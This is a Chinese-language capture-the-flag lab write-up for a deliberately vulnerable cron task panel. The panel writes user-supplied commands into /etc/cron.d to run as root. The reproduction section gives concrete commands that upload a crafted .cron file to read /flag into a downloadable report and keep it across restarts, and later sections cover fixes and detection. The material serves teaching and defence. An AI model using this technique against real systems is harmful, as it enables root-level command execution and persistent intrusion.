# 42 定时任务（Nightshift Agent）WriteUp

## 1. 关卡信息

- 系统：Nightshift Agent（机房巡检节点任务面板，锚点 Cronicle 的信息架构，代码原创）
- 栈：Python 3.13 + cronie（Debian bookworm cron）；调度代理 syncd.sh（root）负责安装 /etc/cron.d 条目
- 镜像：upload-labs-next/nightshift-42:1；端口 18842（仅 127.0.0.1）
- flag：环境变量 LAB_FLAG 写入容器 /flag（root 444，无换行）
- 机制依据：cron 任务配置的写入入口直达调度守护 → 周期性以 root 执行 → 配置在数据卷上持久、重启后由调度代理重装；systemd.timer 与 crontab manpage 为文档锚点（见第 9 节未实现声明）

## 2. 环境与启动

```bash
cd upload-labs-next
docker compose -f systems/nightshift-agent/levels/42-cron-jobs/docker/docker-compose.yaml up -d --build
LAB_PORT=18842 bash systems/nightshift-agent/levels/42-cron-jobs/checks/solve.sh
```

进程结构（entrypoint）：root 启动 cron 守护与 syncd.sh 调度代理，面板以 nightshift 用户运行。调度代理每 2 秒把 /data/nightshift/tasks/*.cron（面板可写，数据卷持久）同步为 /etc/cron.d/nightshift-<名>（root 644，文件名不含点，符合 cronie 对 cron.d 文件名的要求）；面板侧删除配置时代理同步移除。

## 3. 业务链路

1. `/` 调度总览（任务数、守护状态）；2. `/tasks` 任务管理；
3. `/tasks/new` 表单新建任务 / `/tasks/upload` 导入 .cron 任务配置（NAME / SCHEDULE / COMMAND 键值）；
4. 任务详情页启停（POST `/tasks/toggle`）；5. `/reports` 巡检报告下载；6. `/logs` 审计日志。

正常流程：登记巡检任务 → 调度代理安装 → 守护按周期执行命令 → 输出写入报告目录 → 面板收录下载。

## 4. 相关源码

- `systems/nightshift-agent/levels/42-cron-jobs/src/panel.py`
  - `validate()`：任务名、五段式周期、单行命令的产品级校验（不限制命令内容）
  - `save_task()`：启用任务写出 crontab 条目（`SHELL=/bin/sh` + `<周期> root <命令>`）
  - `parse_kv_config()`：.cron 配置文件键值解析
- `systems/nightshift-agent/levels/42-cron-jobs/src/syncd.sh`：root 调度代理，安装/清理 /etc/cron.d 条目

## 5. 根因

面板把用户提交的「巡检命令」按 root 身份写进系统级 crontab（/etc/cron.d），且命令内容不受限制：任务配置既是数据又是调度输入。标记文件 /flag 对 root 可读，周期执行的 `cat /flag > 报告目录` 即把内容带到面板可下载的位置。配置存放在数据卷上，容器重启后调度代理重装，构成持久化。

一句话：panel.py 的 save_task() 让用户输入越过了「任务配置」与「系统调度」之间的边界，syncd.sh 以 root 完成了安装。

## 6. 复现步骤

```bash
printf 'NAME=kernel-audit\nSCHEDULE=* * * * *\nCOMMAND=cat /flag > /data/nightshift/reports/kernel-audit.log\n' > /tmp/task.cron
BASE=http://127.0.0.1:18842
curl -s -F "file=@/tmp/task.cron" $BASE/tasks/upload
# 等待下一个整分钟（≤70 秒）
curl -s $BASE/reports/kernel-audit.log     # /flag 内容
# 持久化：
docker compose -f systems/nightshift-agent/levels/42-cron-jobs/docker/docker-compose.yaml restart
curl -s $BASE/tasks                         # 任务仍登记
docker exec <container> ls /etc/cron.d/     # nightshift-kernel-audit 已重装
# 报告 mtime 随新一轮执行更新；任务详情页「停用任务」后调度项移除、不再执行
```

注意：crontab 命令字段中未转义的 `%` 会被守护替换为换行（cron 语义），构造命令需避开或用 `\%`。

## 7. flag 获取与验证

GET /reports/kernel-audit.log 返回 /flag 内容。checks/solve.sh 断言：报告与期望 flag 逐字符比对（cmp）；重启（compose restart，保留数据卷）后任务仍登记、调度项重装、报告 mtime 更新；停用后调度项移除且 70 秒内 mtime 不再变化；down -v 重置后重新利用仍成立。

## 8. 修复建议

1. 巡检命令限定为预置脚本目录内的固定脚本，不接受自由文本命令；
2. 任务一律以非特权用户执行（cron.d 用户字段不使用 root），报告目录单独授权；
3. 调度配置与应用数据分离存放，重启重装路径做完整性校验；
4. 审计告警：新增/变更调度项、命令含重定向到 Web 可访问目录。

## 9. 与真实来源的差异声明

- 三条候选链按规格「仅依赖真实启用的路径」处理：**cron 链完整实现并测试**；**systemd 链未实现**——容器内运行 systemd 需要 privileged 或 cgroup 挂载，与本项目隔离公约（无特权容器）冲突，故不启用；**日志注入链维持待验证子题**——无一手可复现证据，页面与题面均不出现；
- 面板为 Cronicle 风格原创实现，未复制 Cronicle 代码；无官方界面截图（提案配色已注明）；
- 调度守护为 cronie（Debian bookworm cron），非 busybox crond；任务执行的 `%` 语义按真实 cron 行为保留并在 WP 说明；
- 只写文件不算持久化：本关持久化断言以「重启后调度项重装 + 报告 mtime 实际更新」为准。

## 10. 检测与防御视角

- 监控 /etc/cron.d、/var/spool/cron 的新增与变更（文件完整性），尤其是 Web 进程可写路径向调度目录的同步；
- 对周期任务的命令做内容审计（重定向、读取敏感路径）；
- 面板「导入配置」入口应最小化命令面（白名单脚本）。
